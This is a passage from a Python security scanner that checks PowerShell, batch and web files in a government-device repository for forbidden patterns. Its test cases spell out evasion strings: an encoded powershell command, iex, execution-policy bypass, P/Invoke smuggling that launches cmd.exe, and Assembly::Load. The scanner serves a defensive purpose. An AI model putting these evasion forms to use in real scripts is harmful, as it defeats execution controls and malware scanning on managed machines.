            out.append(host)
    return out


def _in_tag(text: str, pos: int) -> bool:
    """Return True when pos is inside an HTML tag, so "href=" there is an attribute and no assignment.

    Args:
        text: the file's text.
        pos: the position of the name.

    Returns:
        True or False.
    """
    before = text[max(0, pos - 400):pos]
    return bool(re.search(r"<[A-Za-z!][^<>]*$", before))


def _host_names(text: str, spans: list[tuple[int, int, str]]) -> list[tuple[str, int, int, str]]:
    """Return (name, scope start, scope end, host) for each variable that gets a literal outside host.

    Args:
        text: the file's text without comments, with joined strings.
        spans: the function bodies.

    Returns:
        List of rows, in the order of the file.
    """
    found: list[tuple[str, int, int, str]] = []
    for m in RE_ASSIGN.finditer(text):
        name = m.group("ps") or m.group("js") or m.group("js2")
        value = text[m.end():_span_end(text, m.end())]
        if m.group("js2") and _in_tag(text, m.start()):
            continue
        hosts = _outside_hosts(value)
        if not hosts:  # "$b = $a + '/x'": the value starts with a name that holds an outside host
            first = re.match(r"\s*(?:\[\w.]+\]\s*)?[\"'(`]*(?:\$\{)?(\$?[\w:.$]+)", value)
            hosts = [f[3] for f in found if first and first.group(1).lower().split(".")[0] == f[0] and f[1] <= m.start() <= f[2]]
        if hosts:
            inside = [s for s in spans if s[0] <= m.start() <= s[1]]
            wide = not inside or re.match(r"(?i)\$(?:script|global|env):", name)
            low, high = (0, len(text)) if wide else max(inside)[:2]
            found.append((re.sub(r"^\$\w+:", "$", name.lower()), low, high, hosts[0]))
    return found


def _first_argument(part: str) -> str:
    """Return the first argument of a call: fetch reaches only that one, the rest are its options (method, body).

    Args:
        part: the text between the parentheses.

    Returns:
        The text before the first comma that is outside brackets and quotes.
    """
    depth, quote = 0, ""
    for i, ch in enumerate(part):
        if quote:
            quote = "" if ch == quote else quote
        elif ch in "'\"`":
            quote = ch
        elif ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            return part[:i]
    return part


def _request_spans(text: str, suffix: str) -> list[tuple[int, str]]:
    """Return (position, request text) for each request in text.

    Args:
        text: the file's text without comments, with joined strings.
        suffix: lower-case file extension.

    Returns:
        List of (position, request text) tuples.
    """
    out: list[tuple[int, str]] = []
    if suffix not in WEB_SUFFIXES:
        for m in RE_PS_REQUEST.finditer(text):
            start = m.start()
            while start > 0 and not (text[start - 1] == ";" or (text[start - 1] == "\n" and not text[:start - 1].endswith(("`", "|", ",")))):
                start -= 1
            out.append((m.start(), _without_body(text[start:max(m.end(), _span_end(text, m.end()))])))
            bare = RE_BARE_HOST.match(text, m.start())
            if bare:
                out.append((m.start(), "https://" + bare.group(1)))
    if suffix in WEB_SUFFIXES | {".txt"}:
        for m in [*RE_JS_CALL.finditer(text), *RE_CSS_LOAD.finditer(text), *RE_TAG_LOAD.finditer(text)]:
            value = next((g for g in m.groups() if g), None) if m.re.groups else None
            if value:
                out.append((m.start(), "=" + RE_TEXT_ATTRIBUTE.sub("", value)))
            else:
                part = text[m.end():_span_end(text, m.end(), args=True)]
                out.append((m.start(), _first_argument(part) if m.group(0).startswith("fetch") else part))
        out.extend((m.start(), text[m.end():_span_end(text, m.end())]) for m in RE_JS_SET.finditer(text))
    elif suffix not in WEB_SUFFIXES:  # a COM XMLHTTP object in PowerShell
        out.extend((m.start(), text[m.end():_span_end(text, m.end(), args=True)])
                   for m in RE_JS_CALL.finditer(text) if m.group(0).lstrip(".").lstrip().lower().startswith("open"))
    return out


def _web_comments_blanked(text: str) -> str:
    """Blank the JavaScript, CSS and HTML comments that start a line; the line count stays the same.

    Args:
        text: the file's text.

    Returns:
        The text without those comments.
    """
    def blank(m: re.Match[str]) -> str:
        """Return the line ends of a comment."""
        return "\n" * m.group(0).count("\n")
    text = re.sub(r"(?m)^[ \t]*(?:/\*(?:[^*]|\*(?!/))*\*/|<!--(?:[^-]|-(?!->))*-->)", blank, text)
    return re.sub(r"(?m)^[ \t]*//[^\n]*", "", text)


def _cmd_host_findings(rel_path: str, text: str) -> list[str]:
    """Return the NIPR-HOST findings of a .cmd or .bat file.

    Args:
        rel_path: relative path to the file being scanned.
        text: the file's text.

    Returns:
        List of finding strings.
    """
    names: dict[str, str] = {}
    out, lines, i = [], text.splitlines(), 0
    while i < len(lines):
        first, line = i, lines[i]
        while line.rstrip().endswith("^") and i + 1 < len(lines):
            i += 1
            line = line.rstrip()[:-1] + " " + lines[i]
        i += 1
        if RE_CMD_COMMENT.match(line):
            continue
        hosts = _outside_hosts(line)
        given = RE_CMD_SET.match(line)
        if given and hosts:
            names[given.group(1).lower()] = hosts[0]
        request = RE_CMD_REQUEST.search(line)
        if request:
            bare = RE_BARE_HOST.search(line)
            hosts += _outside_hosts("https://" + bare.group(1)) if bare else []
            hosts += [names[n.lower()] for n in re.findall(r"[%!](\w+)[%!]", line) if n.lower() in names]
            out.extend(_host_finding(rel_path, first + 1, h) for h in dict.fromkeys(hosts))
    return out


def _host_finding(rel_path: str, lineno: int, host: str) -> str:
    """Return the text of one NIPR-HOST finding.

    Args:
        rel_path: relative path to the file being scanned.
        lineno: 1-based line number of the request.
        host: the host as the code writes it.

    Returns:
        The finding string.
    """
    return f"{rel_path}:{lineno}: NIPR-HOST request to a host outside DoD365 forbidden ({host})"


def _check_hosts(rel_path: str, suffix: str, text: str) -> list[str]:
    """Flag each request to a literal host outside ALLOWED_HOSTS (NIPR-HOST).

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case file extension.
        text: raw file text.

    Returns:
        List of NIPR-HOST finding strings (empty when clean or not a gov-device file type).
    """
    if suffix in CMD_SUFFIXES:
        return _cmd_host_findings(rel_path, text)
    if suffix not in AMSI_SUFFIXES | WEB_SUFFIXES or not re.search(r"//|\\\\|\\/|(?i:\b(?:iwr|irm|curl|wget|Invoke-(?:Web|Rest)))", text):
        return []
    readings = [text.splitlines()] if suffix in WEB_SUFFIXES else _comment_readings(text, suffix)
    out: list[str] = []
    for lines in readings:
        if suffix not in WEB_SUFFIXES:
            lines = ["" if is_comment_line(ln, suffix) else _code_part(ln) for ln in lines]
        body = "\n".join(lines)
        if suffix in WEB_SUFFIXES | {".txt"}:
            body = _web_comments_blanked(body)
        body = RE_STRING_JOIN.sub(lambda m: "\n" * m.group(0).count("\n"), body)
        body = RE_XML_NAMESPACE.sub("", body)
        spans = _function_spans(body)
        names = _host_names(body, spans)
        for pos, request in _request_spans(body, suffix):
            hosts = _outside_hosts(request) + _names_used(request, names, pos, spans)
            _extend_unique(out, [_host_finding(rel_path, body.count("\n", 0, pos) + 1, h) for h in dict.fromkeys(hosts)])
    return out


def _extend_unique(target: list[str], items: list[str]) -> None:
    """Append each item not already in target, preserving order.

    Args:
        target: finding list to extend in place.
        items: new findings to append.
    """
    for item in items:
        if item not in target:
            target.append(item)


def scan_text(rel_path: str, text: str) -> list[str]:
    """Scan a file's text against all 7 DEC-NIPR invariants and return findings.

    Args:
        rel_path: relative path to the file being scanned.
        text: contents of the file as string.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    lines = text.splitlines()
    is_test = _is_test_file(rel_path)
    ps_like = suffix in {".ps1", ".psm1", ".psd1", ".txt"}
    if ps_like:
        here_pairs, here_closers = _iter_herestring_lines(lines)
        here_lines = {i for i, _ in here_pairs}
        joined = _joined_lines(lines, here_closers)
    else:
        here_lines = set()
        here_closers = {}
        joined = list(lines)

    for idx, line in enumerate(lines):
        # Scan the raw line and, when it starts a backtick-continued statement, the joined statement too:
        # a line is never skipped because of the line above it.
        in_here = idx in here_lines
        skip = here_closers.get(idx, 0)
        texts = [] if is_comment_line(line, suffix, in_herestring=in_here) else [line]
        statement = joined[idx]
        if statement is not None and statement != line and not is_comment_line(statement, suffix, in_herestring=in_here):
            texts.append(statement)
        for stmt in texts:
            _extend_unique(findings, _scan_statement(rel_path, suffix, idx, stmt, lines, is_test, skip_prefix=skip))
    _extend_unique(findings, _check_amsi(rel_path, lines, here_lines, here_closers))
    _extend_unique(findings, _check_fips(rel_path, text, here_lines, here_closers))
    if not is_test:
        _extend_unique(findings, _check_hosts(rel_path, suffix, text))
    if not is_test and ps_like:
        _extend_unique(findings, _check_base64_blocks(rel_path, suffix, lines, here_lines))
        for idx, line in enumerate(lines):
            if RE_REQUIRES_ADMIN.search(line):
                findings.append(f"{rel_path}:{idx + 1}: NIPR-ELEV #Requires -RunAsAdministrator forbidden")
    return findings


def _scan_statement(
    rel_path: str,
    suffix: str,
    idx: int,
    statement: str,
    lines: list[str],
    is_test: bool,
    skip_prefix: int = 0,
) -> list[str]:
    """Check one statement (a raw line or a joined backtick-continued statement) against the invariants.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        idx: zero-based index of the line the statement starts on.
        statement: text to check.
        lines: full list of lines in the file.
        is_test: True for a fixture under tests/ (only invariant 1 applies).
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    lineno = idx + 1
    # Invariant 1 applies everywhere (including tests & CI workflows)
    if RE_EXEC_BYPASS.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 -ExecutionPolicy Bypass/Unrestricted forbidden")
    if is_test:
        return findings
    if RE_SET_EXECPOLICY.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 Set-ExecutionPolicy forbidden (any value, any scope)")
    if RE_ENCODED_CMD.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 -EncodedCommand forbidden")
    if suffix in {".ps1", ".psm1", ".txt"} and RE_UNBLOCK.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 Unblock-File / Zone.Identifier removal forbidden")
    # Invariant 4: hardcoded OneDrive / tenant paths
    if RE_HARDCODED_ONEDRIVE.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-4 hardcoded 'OneDrive - United States Air Force' path forbidden")
    for match in RE_HARDCODED_SITE.finditer(statement):
        slug = match.group(1).lower()
        if slug not in PLACEHOLDER_SITE_SLUGS:
            findings.append(f"{rel_path}:{lineno}: NIPR-4 hardcoded tenant site URL forbidden ({match.group(0)})")
    if suffix in {".ps1", ".psm1", ".psd1", ".txt"}:
        findings.extend(_check_ps_invariants(rel_path, suffix, idx, statement, lines, skip_prefix=skip_prefix))
    if suffix in CMD_SUFFIXES and not RE_CMD_COMMENT.match(statement):
        for code, rules in (("NIPR-RECON", RECON_RULES), ("NIPR-ELEV", ELEV_RULES), ("NIPR-TAMPER", TAMPER_RULES)):
            findings.extend(f"{rel_path}:{lineno}: {code} {kind} forbidden ({m.group(0)})"
                            for kind, pattern in rules for m in pattern.finditer(statement))
    return findings


def tracked_files(root: pathlib.Path) -> list[pathlib.Path]:
    """Return git-tracked files under root, falling back to rglob when not a git repo.

    Args:
        root: repository root Path.

    Returns:
        List of Path objects for tracked files.
    """
    res = subprocess.run(
        ["git", "-C", str(root), "ls-files", "-z"],
        capture_output=True,
        text=True,
        check=False,
    )
    if res.returncode == 0 and res.stdout:
        paths = []
        for entry in res.stdout.split("\0"):
            if entry:
                p = root / entry
                if p.is_file():
                    paths.append(p)
        return paths
    return [p for p in root.rglob("*") if p.is_file()]


def should_scan(rel_path: str) -> bool:
    """Return True if rel_path should be scanned by nipr_guard."""
    norm = rel_path.replace("\\", "/")
    if norm == SELF_REL:
        return False
    if any(norm.startswith(prefix) for prefix in SKIP_PREFIXES):
        return False
    return pathlib.PurePosixPath(norm).suffix.lower() in SCAN_SUFFIXES


def scan_repo(root: pathlib.Path, paths: list[str] | None = None) -> list[str]:
    """Scan all eligible files under root (or explicit paths) and return findings.

    Args:
        root: repository root directory Path.
        paths: optional list of string file paths to scan explicitly.

    Returns:
        List of violation finding strings across all scanned targets.
    """
    findings: list[str] = []
    if paths:
        targets = [pathlib.Path(p).resolve() for p in paths]
    else:
        targets = tracked_files(root)
    for path in targets:
        if not path.is_file():
            continue
        try:
            rel = path.resolve().relative_to(root.resolve()).as_posix()
        except ValueError:
            rel = path.name
        if not paths and not should_scan(rel):
            continue
        try:
            text = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        findings.extend(scan_text(rel, text))
    return findings


def _pinvoke_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-2 P/Invoke unit test cases: the old Anax window DPI/AUMID forms are caught everywhere (no allowlist).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    dpi_ok = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern IntPtr SetThreadDpiAwarenessContext(IntPtr c);' -ErrorAction Stop"
    )
    rade_try_ok = (
        "try { Add-Type -Namespace Rade -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();' } catch {}"
    )
    aumid_ok = (
        "Add-Type -Namespace Anax -Name Aumid -MemberDefinition "
        "'[DllImport(\"shell32.dll\",CharSet=CharSet.Unicode)] public static extern int "
        "SetCurrentProcessExplicitAppUserModelID(string id);'"
    )
    mismatched_dll = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"shell32.dll\")] public static extern bool SetProcessDPIAware();'"
    )
    sneaky = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"kernel32.dll\")] public static extern IntPtr GetCurrentProcess();'"
    )
    return [
        ("NIPR-2 catches DPI P/Invoke in engine/ (allowlist removed)", "engine/anax_ui.ps1", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches DPI P/Invoke in built .txt paste (allowlist removed)", "paste/anax.txt", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches legacy Rade.Dpi after G6 cutover", "engine/anax_ui.ps1", rade_try_ok, "NIPR-2"),
        ("NIPR-2 catches AUMID P/Invoke in engine/ (allowlist removed)", "engine/anax_ui.ps1", aumid_ok, "NIPR-2"),
        ("NIPR-2 catches AUMID P/Invoke in built .txt paste (allowlist removed)", "paste/anax.txt", aumid_ok, "NIPR-2"),
        ("NIPR-2 catches DPI P/Invoke outside engine/", "src/app/WebBridge.ps1", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches mismatched DLL/API pair in Anax.Dpi", "engine/ui.ps1", mismatched_dll, "NIPR-2"),
        ("NIPR-2 catches non-DPI DllImport in Anax.Dpi", "engine/ui.ps1", sneaky, "NIPR-2"),
    ] + _pinvoke_smuggling_cases(dpi_ok)


def _pinvoke_smuggling_cases(dpi_ok: str) -> list[tuple[str, str, str, str]]:
    """Build adversarial NIPR-2 P/Invoke smuggling regression test cases.

    Args:
        dpi_ok: valid single-line Anax.Dpi statement used as a smuggling prefix.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    non_extern = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware(); "
        "public static void Pwn() { System.Diagnostics.Process.Start(\"cmd.exe\"); }'"
    )
    entrypoint = (
        "Add-Type -Namespace Anax -Name Aumid -MemberDefinition "
        "'[DllImport(\"shell32.dll\", EntryPoint=\"ShellExecuteW\")] "
        "public static extern IntPtr SetCurrentProcessExplicitAppUserModelID(IntPtr h);'"
    )
    verbatim_dll = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware(); "
        "[DllImport(@\"kernel32.dll\")] public static extern System.IntPtr LoadLibrary(string n);'"
    )
    concat_evil = "Add-Type -Namespace Anax -Name Dpi -MemberDefinition ($evil + '[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();')"
    semi_smuggle = dpi_ok + "; Add-Type -Type" + "Def $evil"
    catch_smuggle = "try { " + dpi_ok + " } catch { Add-Type -Type" + "Def $evil }"
    txt_splat = dpi_ok + "; $p = @{ Type" + "Definition = $evil }; Add-Type @p"
    return [
        ("NIPR-2 catches non-extern C# method in Anax.Dpi", "engine/ui.ps1", non_extern, "NIPR-2"),
        ("NIPR-2 catches EntryPoint redirect in Anax.Aumid", "engine/ui.ps1", entrypoint, "NIPR-2"),
        ("NIPR-2 catches verbatim @kernel32.dll smuggling", "engine/ui.ps1", verbatim_dll, "NIPR-2"),
        ("NIPR-2 catches dynamic string concat in Anax.Dpi", "engine/ui.ps1", concat_evil, "NIPR-2"),
        ("NIPR-2 catches semicolon-smuggled Add-Type -TypeDef", "engine/ui.ps1", semi_smuggle, "NIPR-2"),
        ("NIPR-2 catches catch-block smuggled Add-Type -TypeDef", "engine/ui.ps1", catch_smuggle, "NIPR-2"),
        ("NIPR-2 catches splatted TypeDefinition in .txt paste", "paste/anax.txt", txt_splat, "NIPR-2"),
    ]


def _encoded_code_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-5 encoded-command and base64 PowerShell paste-embed test cases.

    Args:
        None.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    enc_full = "powershell.exe -Encoded" + "Command JABhAD0AMQA="
    enc_encod = "powershell.exe -Enc" + "od JABhAD0AMQA="
    enc_enco = "pwsh -En" + "co JABhAD0AMQA="
    enc_short = "powershell.exe -E" + "nc JABhAD0AMQA="
    enc_ec = "pwsh -E" + "C JABhAD0AMQA="
    enc_e = "powershell.exe -NoProfile -" + "e JABhAD0AMQAwADAAMAAwAA=="
    b64_kind = "Kind = 'ba" + "se64'"
    psm1_b64 = "$files += @{ Dir = 'src'; Name = 'Foo.psm1'; " + b64_kind + "; Sha = '0123456789ab' }"
    ps1_b64 = "$files += @{ " + b64_kind + "; Dir = 'src'; Name = 'Run.ps1'; Sha = '0123456789ab' }"
    zip_b64 = "$files += @{ Dir = 'flow'; Name = '90161Z-T24-full-flows-r6.zip'; " + b64_kind + " }"
    psm1_txt = "$files += @{ Dir = 'src'; Name = 'Foo.psm1'; Kind = 'text'; Sha = '0123456789ab' }"
    area52_ok = "$url = 'https://org.area52.example/sites/example'"   # invented host (AGENTS.md "Data boundary": example in code)
    return [
        ("NIPR-5 catches -EncodedCommand in ps1", "engine/run.ps1", enc_full, "NIPR-5"),
        ("NIPR-5 catches -Encod prefix in ps1", "engine/run.ps1", enc_encod, "NIPR-5"),
        ("NIPR-5 catches -Enco prefix in ps1", "engine/run.ps1", enc_enco, "NIPR-5"),
        ("NIPR-5 catches -Enc alias in txt paste", "dist/paste.txt", enc_short, "NIPR-5"),
        ("NIPR-5 catches -EC alias in workflow", ".github/workflows/ci.yml", enc_ec, "NIPR-5"),
        ("NIPR-5 catches powershell -e <base64>", "engine/run.ps1", enc_e, "NIPR-5"),
        ("NIPR-5 allows -Encoding UTF8", "engine/run.ps1", "Get-Content $p -Encoding UTF8", ""),
        ("NIPR-5 allows grep -e in shell", "scripts/check.sh", "grep -e foo -e bar file.txt", ""),
        ("NIPR-5 catches Kind='base64' on .psm1 in txt paste", "dist/paste.txt", psm1_b64, "NIPR-5"),
        ("NIPR-5 catches Kind='base64' on .ps1 in txt paste", "dist/paste.txt", ps1_b64, "NIPR-5"),
        ("NIPR-5 catches Kind='base64' on .zip flow embed in txt paste", "dist/paste.txt", zip_b64, "NIPR-5"),
        ("NIPR-5 allows Kind='text' on .psm1 in txt paste", "dist/paste.txt", psm1_txt, ""),
        ("NIPR-5 allows .area52. untouched", "engine/net.ps1", area52_ok, ""),
    ] + _base64_hard_guard_test_cases()


def _base64_hard_guard_test_cases() -> list[tuple[str, str, str, str]]:
    """Build positive and negative NIPR-5 base64 blob and payload test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    b64_kind = "Kind = 'ba" + "se64'"
    png_b64 = "$files += @{ Dir = 'img'; Name = 'logo.png'; " + b64_kind + " }"
    zip_magic = "UEs" + "DBBQAAAAIA" + ("A" * 24)
    long_b64 = "A" * 280
    short_b64 = "SGVsbG8="
    from_b64 = "[System.Convert]::FromBase64" + "String"
    multiline_block = "\n".join([
        "$blob = @'",
        "A" * 76,
        "B" * 76,
        "C" * 76,
        "D" * 76,
        "'@",
    ])
    var_literal_decode = f"$logo = '{long_b64}'\n$bytes = {from_b64}($logo)"
    data_uri_long = f"$img = 'data:image/svg+xml;ba' + 'se64,' # ok\n$src = 'data:image/svg+xml;base64,{long_b64}'"
    data_uri_short = f"$src = 'data:image/svg+xml;base64,{short_b64}'"
    anax_extract = f"[System.IO.File]::WriteAllBytes($path, {from_b64}(($f.Data -replace '\\s', '')))"
    ion_mime = f"$bytes = {from_b64}($clean)"
    anax_kind_eq = "if ($f.Kind -eq 'base64') { $n++ }"
    return [
        ("NIPR-5 catches Kind='base64' on .png in txt paste", "dist/paste.txt", png_b64, "NIPR-5"),
        ("NIPR-5 catches UEsDB zip magic blob in txt paste", "dist/paste.txt", zip_magic, "NIPR-5"),
        ("NIPR-5 catches UEsDB zip magic blob in ps1", "engine/flow.ps1", f"$z = '{zip_magic}'", "NIPR-5"),
        ("NIPR-5 catches multi-line base64 block in txt paste", "dist/paste.txt", multiline_block, "NIPR-5"),
        ("NIPR-5 catches multi-line base64 block in ps1", "engine/logo.ps1", multiline_block, "NIPR-5"),
        ("NIPR-5 catches >256-char literal in FromBase64String", "engine/run.ps1", f"$b = {from_b64}('{long_b64}')", "NIPR-5"),
        ("NIPR-5 catches >256-char variable literal with FromBase64String", "engine/logo.ps1", var_literal_decode, "NIPR-5"),
        ("NIPR-5 catches >256-char base64 data URI in txt paste", "dist/paste.txt", data_uri_long, "NIPR-5"),
        ("NIPR-5 allows variable-arg FromBase64String($clean) in psm1", "src/ContainerText.psm1", ion_mime, ""),
        ("NIPR-5 allows Anax extractor FromBase64String($f.Data) in ps1", "engine/ps/03-files.ps1", anax_extract, ""),
        ("NIPR-5 allows runtime Kind -eq 'base64' check in ps1", "engine/ps/03-files.ps1", anax_kind_eq, ""),
        ("NIPR-5 allows short <=256-char FromBase64String literal", "engine/run.ps1", f"$b = {from_b64}('{short_b64}')", ""),
        ("NIPR-5 allows short <=256-char base64 data URI", "dist/paste.txt", data_uri_short, ""),
    ]


def _sweep_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the test cases of the forms added in the 2026-12-03 sweep (invariants 1, 2, 5, 6 and the test-file scope).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    iex = "i" + "ex"
    ep = "-Execution" + "Policy"
    bp = "By" + "pass"
    hidden = "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden -File app.ps1'"
    spt = "[Net.SecurityProtocol" + "Type]"
    sp = "[Net.ServicePointManager]::SecurityProtocol = "
    at = "Add-" + "Type"
    return [
        ("NIPR-5 catches iex at a pipeline end", "engine/run.ps1", "$c | " + iex, "NIPR-5"),
        ("NIPR-5 catches iex at a pipeline end, no spaces", "engine/run.ps1", "$c|" + iex, "NIPR-5"),
        ("NIPR-5 catches iex before a semicolon", "engine/run.ps1", "$c | " + iex + ";", "NIPR-5"),
        ("NIPR-5 allows a variable named like iex", "engine/run.ps1", "$" + iex + "Path = 'a'", ""),
        ("NIPR-5 catches iex closing a subexpression", "engine/run.ps1", "$(Get-Content a | " + iex + ")", "NIPR-5"),
        ("NIPR-5 allows iex/x in a paste note", "dist/paste.txt", "# zero " + iex + "/ScriptBlock calls", ""),
        ("NIPR-5 catches InvokeCommand.InvokeScript", "engine/run.ps1",
         "$ExecutionContext.InvokeCommand.Invoke" + "Script($s)", "NIPR-5"),
        ("NIPR-5 catches InvokeCommand.NewScriptBlock", "engine/run.ps1",
         "& ($ExecutionContext.InvokeCommand.NewScript" + "Block($s))", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 enum value Tls", "engine/net.ps1", sp + spt + "::Tls", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 as 192", "engine/net.ps1", sp + "19" + "2", "NIPR-5"),
        ("NIPR-5 catches TLS 1.1 as 768", "engine/net.ps1", sp + "76" + "8", "NIPR-5"),
        ("NIPR-5 catches Ssl3 as a cast of 48", "engine/net.ps1", sp + spt + "4" + "8", "NIPR-5"),
        ("NIPR-5 allows Tls12", "engine/net.ps1", sp + spt + "::Tls12", ""),
        ("NIPR-1 catches the colon form", "engine/run.ps1", "powershell.exe " + ep + ":" + bp + " -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches a quoted value", "engine/run.ps1", "powershell.exe " + ep + ' "' + bp + '" -File a.ps1', "NIPR-1"),
        ("NIPR-1 catches the -ex prefix", ".github/workflows/ci.yml", "powershell -ex " + bp.lower() + " -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches the -exe prefix with Unrestricted", "engine/run.ps1",
         "pwsh -exe Unre" + "stricted -File a.ps1", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy with a quoted value", "engine/run.ps1",
         "Set-" + ep[1:] + " " + ep + " '" + bp + "' -Scope Process", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy RemoteSigned", "engine/run.ps1",
         "Set-" + ep[1:] + " RemoteSigned -Scope Process", "NIPR-1"),
        ("NIPR-1 catches Set-ExecutionPolicy in a paste", "paste/app.txt", "Set-" + ep[1:] + " -Scope CurrentUser Default", "NIPR-1"),
        ("NIPR-1 skips Set-ExecutionPolicy in a test file", "tests/Run-Tests.ps1", "Set-" + ep[1:] + " RemoteSigned", ""),
        ("NIPR-1 allows reading the policy preference clear", "engine/run.ps1", "Remove-Item Env:PSExecutionPolicyPreference", ""),
        ("NIPR-1 allows RemoteSigned", "engine/run.ps1", "powershell.exe " + ep + " RemoteSigned -File a.ps1", ""),
        ("NIPR-2 catches Add-Type continued by a backtick", "engine/ui.ps1",
         at + " `\n    -Type" + "Definition $src", "NIPR-2"),
        ("NIPR-2 catches splatted TypeDefinition", "engine/ui.ps1",
         "$p = @{ Type" + "Definition = $src }\n" + at + " @p", "NIPR-2"),
        ("NIPR-2 allows Add-Type -AssemblyName continued by a backtick", "engine/ui.ps1",
         at + " `\n    -AssemblyName System.Drawing", ""),
        ("NIPR-5 catches iex on a continued line", "engine/run.ps1", "Write-Output `\n    ($c | " + iex + ")", "NIPR-5"),
        ("test scope: test_*.ps1 outside tests/ is scanned", "scripts/gov/test_x.ps1", iex + " $a", "NIPR-5"),
        ("test scope: *.tests.ps1 outside tests/ is scanned", "scripts/gov/Run.tests.ps1", iex + " $a", "NIPR-5"),
        ("test scope: a fixture under tests/ is skipped", "tests/Run-Tests.ps1", iex + " $a", ""),
        ("NIPR-6 catches a comment that only names a common word", "engine/run.ps1",
         "# show console text\n" + hidden, "NIPR-6"),
        ("NIPR-6 catches a marker with no reason", "engine/run.ps1", "# SECURITY-" + "REVIEWER:\n" + hidden, "NIPR-6"),
        ("NIPR-6 allows the NIPR-6 reviewer marker with a reason", "engine/run.ps1",
         "# NIPR-6 " + "reviewer: hides only the console behind the visible GUI\n" + hidden, ""),
    ]


def _review_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the test cases from the review of the 2026-12-03 sweep (a comment ending in a backtick, TLS forms).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    iex = "i" + "ex"
    spt = "[Net.SecurityProtocol" + "Type]"
    sp = "[Net.ServicePointManager]::SecurityProtocol = "
    return [
        ("NIPR-5 catches iex after a comment ending in a backtick", "engine/run.ps1", "# x `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches iex after a code line whose comment ends in a backtick", "engine/run.ps1",
         "$b = 1 # c `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches iex after a comment ending in a backtick in a paste", "dist/paste.txt",
         "# x `\n" + iex + " $a", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 added with -bor 192", "engine/net.ps1",
         sp + "[Net.ServicePointManager]::SecurityProtocol -bor " + "19" + "2", "NIPR-5"),
        ("NIPR-5 catches TLS 1.0 as a quoted string", "engine/net.ps1", sp + "'T" + "ls'", "NIPR-5"),
        ("NIPR-5 catches TLS 1.1 as a quoted cast", "engine/net.ps1", sp + spt + "'Tls" + "11'", "NIPR-5"),
        ("NIPR-5 allows a quoted Tls12", "engine/net.ps1", sp + "'Tls12'", ""),
    ]


def _amsi_zero_exempt_cases() -> list[tuple[str, str, str, str]]:
    """Build zero-exemption NIPR-AMSI test cases (runspaces, here-strings, split-base64, Assembly::Load, Bypass, pastes).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "src/app/WebBridge.ps1"
    rogue1 = "RunspaceFactory]::CreateRunspace()"
    rogue2 = "$ps = [powershell]::Create()"
    anax_helper = (
        "function Invoke-AnaxRunspace {\n"
        "    $ps = [powershell]::Create()\n"
        "    $rs = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspace()\n"
        "}"
    )
    here_code = "@'\nparam($a, $b)\nfunction Do-Thing { }\n'@"
    here_prose = "@'\nThis is plain prose text.\nNo PowerShell here.\n'@"
    split_b64 = "[Convert]::FromBase64" + "String('ABC' + 'DEF==')"
    split_b64_join = "[Convert]::FromBase64" + "String(($a, $b) -join '')"
    normal_b64 = "[Convert]::FromBase64" + "String($encoded)"
    asm_load = "[System.Reflection.Assembly]::Load($bytes)"
    asm_load2 = "[Reflection.Assembly]::LoadFrom('x.dll')"
    bypass_lit = "$policy = 'By" + "pass'"
    bypass_split = "$ep = 'By" + "' + 'pass'"
    hidden_txt_line = "Start-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    return [
        ("AMSI catches RunspaceFactory in app source", app, rogue1, "NIPR-AMSI"),
        ("AMSI catches [powershell]::Create in app source", app, rogue2, "NIPR-AMSI"),
        ("AMSI catches RunspaceFactory in engine/ (no longer exempt)", "engine/run.ps1", rogue1, "NIPR-AMSI"),
        ("AMSI allows runspace in Invoke-AnaxRunspace helper file", "engine/ps/runspace.ps1", anax_helper, ""),
